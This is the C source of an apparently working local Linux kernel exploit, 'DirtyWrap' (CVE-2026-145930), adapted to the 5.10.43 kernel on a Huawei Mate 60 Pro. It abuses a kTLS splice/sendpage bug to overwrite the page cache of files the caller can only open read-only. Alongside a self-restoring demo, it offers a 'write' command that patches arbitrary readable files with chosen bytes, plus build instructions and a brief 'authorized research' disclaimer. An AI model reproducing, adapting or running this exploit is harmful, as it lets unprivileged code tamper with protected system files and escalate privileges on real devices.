// SPDX-License-Identifier: MIT
/*
 * dirtywrap_510.c -- DirtyWrap (CVE-2026-145930) adapted to the Linux 5.10.43
 *                    kernel shipped with ALN-AL80 (HUAWEI Mate 60 Pro,
 *                    ALN-LGRP1-CHN 104.2.0.226 / HarmonyOS 4.x, Kirin 9000S)
 *
 * What the kernel does (verified on the extracted ALN-AL80 104.2.0.226 Image):
 *   - kTLS is built in (tls_init, tls_sw_sendmsg, tls_sw_sendpage, sk_msg_clone,
 *     sk_msg_memcopy_from_iter are all present in kallsyms).
 *   - tls_sw_do_sendpage() adds the spliced page to msg_plaintext with
 *     sk_msg_page_add() and does NOT touch sg.curr / sg.copybreak
 *     (= upstream 5.10, i.e. before c5a595000e26 "net: tls, update curr on
 *     splice as well").  tls_sw_sendmsg() calls tls_clone_plaintext_msg() ->
 *     sk_msg_clone() and then sk_msg_memcopy_from_iter() starting at the stale
 *     cursor (curr = 0, copybreak = 0 on a fresh record, which is the file page).
 *
 * Exploit sequence per page (deterministic, no race needed on 5.10):
 *   1. splice(target_file -> pipe)                         // page-cache page
 *   2. splice(pipe -> kTLS socket, SPLICE_F_MORE)          // slot 0 = file page, record stays open
 *   3. send(kTLS socket, payload, MSG_MORE)                // memcopy starts at curr=0 -> lands in file page
 *   4. send(kTLS socket, "Z", 0)                           // flush record
 *   5. pread(target_file) to verify
 *
 * The page-cache page is modified in memory only; the file on disk is untouched
 * and the change disappears after eviction (posix_fadvise DONTNEED) or reboot.
 *
 * For authorized security research on devices you own.
 *
 * Build (static aarch64):
 *   aarch64-linux-gnu-gcc -O2 -static -s -o dirtywrap_510 dirtywrap_510.c
 */
#define _GNU_SOURCE
#include <arpa/inet.h>
#include <errno.h>
#include <fcntl.h>
#include <netinet/in.h>
#include <netinet/tcp.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/socket.h>
#include <sys/stat.h>
#include <sys/types.h>
#include <sys/utsname.h>
#include <unistd.h>

#ifndef SOL_TLS
#define SOL_TLS 282
#endif
#ifndef TLS_TX
#define TLS_TX 1
#endif
#ifndef TCP_ULP
#define TCP_ULP 31
#endif
#ifndef SPLICE_F_MORE
#define SPLICE_F_MORE 4
#endif

#define PAGE_SZ 4096

/* TLS 1.2, TLS_CIPHER_AES_GCM_128 (51) with an all-zero key.
 * The record is corrupted on purpose; the key value does not matter. */
static const uint8_t kCryptoInfo[40] = { 0x03, 0x03, 0x33 };

struct dw_ctx {
    int tls_fd;
};

static void die(const char *what)
{
    fprintf(stderr, "[-] %s: %s\n", what, strerror(errno));
}

/* ------------------------------------------------------------------ */
/* kTLS socket                                                        */
/* ------------------------------------------------------------------ */

static int tls_sock_open(void)
{
    int fd = socket(AF_INET, SOCK_STREAM, 0);
    if (fd < 0) { die("socket"); return -1; }

    struct sockaddr_in sa;
    memset(&sa, 0, sizeof(sa));
    sa.sin_family = AF_INET;
    sa.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
    sa.sin_port = 0;
    if (bind(fd, (struct sockaddr *)&sa, sizeof(sa)) < 0) { die("bind"); close(fd); return -1; }

    socklen_t sl = sizeof(sa);
    if (getsockname(fd, (struct sockaddr *)&sa, &sl) < 0) { die("getsockname"); close(fd); return -1; }
    if (connect(fd, (struct sockaddr *)&sa, sizeof(sa)) < 0) { die("connect"); close(fd); return -1; }

    if (setsockopt(fd, SOL_TCP, TCP_ULP, "tls", 4) < 0) {
        fprintf(stderr, "[-] setsockopt(TCP_ULP,\"tls\"): %s\n", strerror(errno));
        close(fd);
        return -1;
    }
    if (setsockopt(fd, SOL_TLS, TLS_TX, kCryptoInfo, sizeof(kCryptoInfo)) < 0) {
        fprintf(stderr, "[-] setsockopt(SOL_TLS, TLS_TX): %s\n", strerror(errno));
        close(fd);
        return -1;
    }
    return fd;
}

static void tls_drain(int fd)
{
    uint8_t buf[65536];
    for (;;) {
        ssize_t r = recv(fd, buf, sizeof(buf), MSG_DONTWAIT);
        if (r <= 0)
            break;
    }
}

/* ------------------------------------------------------------------ */
/* DirtyWrap page-cache write (Linux 5.10 sendpage / sendmsg path)    */
/* ------------------------------------------------------------------ */

/* Write n bytes (n <= page-left, n <= 4096) into the page cache of the file
 * referred to by file_fd (must be opened O_RDONLY) at file offset foff.
 * Returns 0 on verified success, -1 otherwise. */
static int dw_write_chunk(int tls_fd, int file_fd, off_t foff,
                          const uint8_t *data, size_t n)
{
    int pfd[2];
    if (pipe(pfd) < 0) { die("pipe"); return -1; }

    loff_t off = (loff_t)foff;
    ssize_t r = splice(file_fd, &off, pfd[1], NULL, n, 0);
    if (r != (ssize_t)n) {
        fprintf(stderr, "[-] splice(file->pipe) off=%lld n=%zu: %s (%zd)\n",
                (long long)foff, n, r < 0 ? strerror(errno) : "short", r);
        close(pfd[0]); close(pfd[1]);
        return -1;
    }

    /* This is the sendpage() call: tls_sw_do_sendpage() puts the file page
     * into msg_plaintext slot 0 and leaves sg.curr = 0 / copybreak = 0. */
    r = splice(pfd[0], NULL, tls_fd, NULL, n, SPLICE_F_MORE);
    if (r != (ssize_t)n) {
        fprintf(stderr, "[-] splice(pipe->ktls) n=%zu: %s (%zd)\n",
                n, r < 0 ? strerror(errno) : "short", r);
        close(pfd[0]); close(pfd[1]);
        return -1;
    }

    /* tls_sw_sendmsg(): clones encrypted pages, then copies from the stale
     * cursor into msg_plaintext slot 0 == the spliced file page. */
    r = send(tls_fd, data, n, MSG_MORE);
    if (r != (ssize_t)n) {
        fprintf(stderr, "[-] send(payload) n=%zu: %s (%zd)\n",
                n, r < 0 ? strerror(errno) : "short", r);
        close(pfd[0]); close(pfd[1]);
        return -1;
    }

    /* Finish the record (MSG_MORE clear -> eor) and drain the loopback peer. */
    if (send(tls_fd, "Z", 1, 0) < 0)
        die("send(flush)");
    tls_drain(tls_fd);
    close(pfd[0]);
    close(pfd[1]);

    /* Verify through the read-only fd: hits the same page cache. */
    uint8_t *chk = malloc(n);
    if (!chk) return -1;
    ssize_t got = pread(file_fd, chk, n, foff);
    int ok = (got == (ssize_t)n) && (memcmp(chk, data, n) == 0);
    free(chk);
    return ok ? 0 : -1;
}

/* Full write: splits into page-bounded chunks, retries a few times. */
static int dw_write(int tls_fd, int file_fd, off_t foff,
                    const uint8_t *data, size_t len, int verbose)
{
    size_t pos = 0;
    while (pos < len) {
        size_t pageleft = PAGE_SZ - (((size_t)foff + pos) & (PAGE_SZ - 1));
        size_t n = len - pos;
        if (n > pageleft) n = pageleft;
        if (n > PAGE_SZ) n = PAGE_SZ;

        int ok = 0;
        for (int attempt = 1; attempt <= 8 && !ok; attempt++) {
            if (dw_write_chunk(tls_fd, file_fd, foff + (off_t)pos, data + pos, n) == 0) {
                ok = 1;
            } else if (verbose) {
                fprintf(stderr, "[*] retry %d at 0x%zx (n=%zu)\n", attempt, (size_t)foff + pos, n);
            }
        }
        if (!ok) {
            fprintf(stderr, "[-] write failed at file offset 0x%zx\n", (size_t)foff + pos);
            return -1;
        }
        pos += n;
    }
    return 0;
}

/* ------------------------------------------------------------------ */
/* Commands                                                           */
/* ------------------------------------------------------------------ */

static int parse_hex(const char *hex, uint8_t **out, size_t *outlen)
{
    size_t l = strlen(hex);
    if (l == 0 || (l & 1)) return -1;
    size_t n = l / 2;
    uint8_t *b = malloc(n);
    if (!b) return -1;
    for (size_t i = 0; i < n; i++) {
        unsigned v;
        if (sscanf(hex + 2 * i, "%2x", &v) != 1) { free(b); return -1; }
        b[i] = (uint8_t)v;
    }
    *out = b; *outlen = n;
    return 0;
}

static int cmd_check(void)
{
    struct utsname u;
    if (uname(&u) != 0) { die("uname"); return 1; }
    printf("[i] uname: %s %s %s\n", u.sysname, u.release, u.machine);
    printf("[i] uid=%d euid=%d\n", getuid(), geteuid());

    int fd = tls_sock_open();
    if (fd < 0) {
        printf("[-] TCP_ULP \"tls\" is NOT usable here.\n");
        return 1;
    }
    printf("[+] TCP_ULP \"tls\" + TLS_TX(AES-GCM-128) attached: kTLS online\n");
    close(fd);
    return 0;
}

static int cmd_write(const char *path, const char *offstr, const char *hex)
{
    off_t off = (off_t)strtoull(offstr, NULL, 0);
    uint8_t *data = NULL;
    size_t len = 0;
    if (parse_hex(hex, &data, &len) != 0) {
        fprintf(stderr, "[-] bad hex payload\n");
        return 1;
    }
    int file_fd = open(path, O_RDONLY);
    if (file_fd < 0) { die("open(target, O_RDONLY)"); free(data); return 1; }

    int tls_fd = tls_sock_open();
    if (tls_fd < 0) { close(file_fd); free(data); return 1; }

    int rc = dw_write(tls_fd, file_fd, off, data, len, 1);
    if (rc == 0) {
        printf("[+] page cache of %s patched at 0x%llx (%zu bytes), verified by pread\n",
               path, (unsigned long long)off, len);
        printf("[i] on-disk file unchanged; evict page cache (posix_fadvise DONTNEED) "
               "or reboot to restore\n");
    } else {
        printf("[-] DirtyWrap write failed\n");
    }
    close(tls_fd);
    close(file_fd);
    free(data);
    return rc == 0 ? 0 : 1;
}

static int cmd_demo(const char *path)
{
    struct utsname u;
    if (uname(&u) == 0)
        printf("[i] kernel: %s (%s)\n", u.release, u.machine);
    printf("[i] running as uid=%d euid=%d\n", getuid(), geteuid());

    const size_t total = 8192;
    uint8_t *orig = malloc(total);
    if (!orig) return 1;
    for (size_t i = 0; i < total; i++)
        orig[i] = (uint8_t)(0x41 + (i % 26));          /* A..Z pattern */

    int wfd = open(path, O_RDWR | O_CREAT | O_TRUNC, 0644);
    if (wfd < 0) { die("create demo file"); free(orig); return 1; }
    if (write(wfd, orig, total) != (ssize_t)total) { die("write demo file"); close(wfd); free(orig); return 1; }
    fsync(wfd);
    close(wfd);

    /* Re-open read-only: the exploit must not hold any write permission. */
    int rfd = open(path, O_RDONLY);
    if (rfd < 0) { die("open O_RDONLY"); free(orig); return 1; }

    int tls_fd = tls_sock_open();
    if (tls_fd < 0) { close(rfd); free(orig); return 1; }
    printf("[+] kTLS socket ready (TCP_ULP=tls, TLS_TX AES-GCM-128)\n");

    static const char msg1[] = "DIRTYWRAP@5.10.43 ALN-AL80 page0";
    static const char msg2[] = "DIRTYWRAP@5.10.43 ALN-AL80 page1";
    off_t off1 = 0;
    off_t off2 = PAGE_SZ + 0x80;

    int rc1 = dw_write(tls_fd, rfd, off1, (const uint8_t *)msg1, sizeof(msg1) - 1, 1);
    int rc2 = dw_write(tls_fd, rfd, off2, (const uint8_t *)msg2, sizeof(msg2) - 1, 1);

    uint8_t rb[64];
    memset(rb, 0, sizeof(rb));
    pread(rfd, rb, sizeof(msg1) - 1, off1);
    printf("[%s] page0 readback: \"%.*s\"\n", rc1 == 0 ? "+" : "-", (int)(sizeof(msg1) - 1), rb);
    memset(rb, 0, sizeof(rb));
    pread(rfd, rb, sizeof(msg2) - 1, off2);
    printf("[%s] page1 readback: \"%.*s\"\n", rc2 == 0 ? "+" : "-", (int)(sizeof(msg2) - 1), rb);

    /* Restore by evicting the (clean) page-cache pages; falls back to writing
     * the original bytes back through the same primitive. */
    posix_fadvise(rfd, 0, 0, POSIX_FADV_DONTNEED);
    uint8_t *chk = malloc(total);
    pread(rfd, chk, total, 0);
    int restored = (memcmp(chk, orig, total) == 0);
    if (!restored) {
        printf("[*] page still cached after fadvise, restoring with the primitive\n");
        dw_write(tls_fd, rfd, 0, orig, total, 0);
        pread(rfd, chk, total, 0);
        restored = (memcmp(chk, orig, total) == 0);
    }
    printf("[%s] restore check: %s\n", restored ? "+" : "-", restored ? "original content back" : "NOT restored");

    free(chk);
    close(tls_fd);
    close(rfd);
    free(orig);

    int pass = (rc1 == 0 && rc2 == 0 && restored);
    printf("%s\n", pass ? "RESULT: PASS" : "RESULT: FAIL");
    return pass ? 0 : 1;
}

static void usage(const char *p)
{
    fprintf(stderr,
        "dirtywrap_510 -- CVE-2026-145930 adapted for Linux 5.10.43 (ALN-AL80)\n"
        "usage:\n"
        "  %s check                        probe kTLS availability\n"
        "  %s demo [path]                  self-test on a scratch file (default /data/local/tmp/dw_demo.bin)\n"
        "  %s write <path> <off> <hex>     patch page cache of <path> (opened O_RDONLY)\n",
        p, p, p);
}

int main(int argc, char **argv)
{
    setvbuf(stdout, NULL, _IONBF, 0);
    if (argc < 2) { usage(argv[0]); return 2; }
    if (!strcmp(argv[1], "check")) return cmd_check();
    if (!strcmp(argv[1], "demo")) return cmd_demo(argc > 2 ? argv[2] : "/data/local/tmp/dw_demo.bin");
    if (!strcmp(argv[1], "write") && argc == 5) return cmd_write(argv[2], argv[3], argv[4]);
    usage(argv[0]);
    return 2;
}
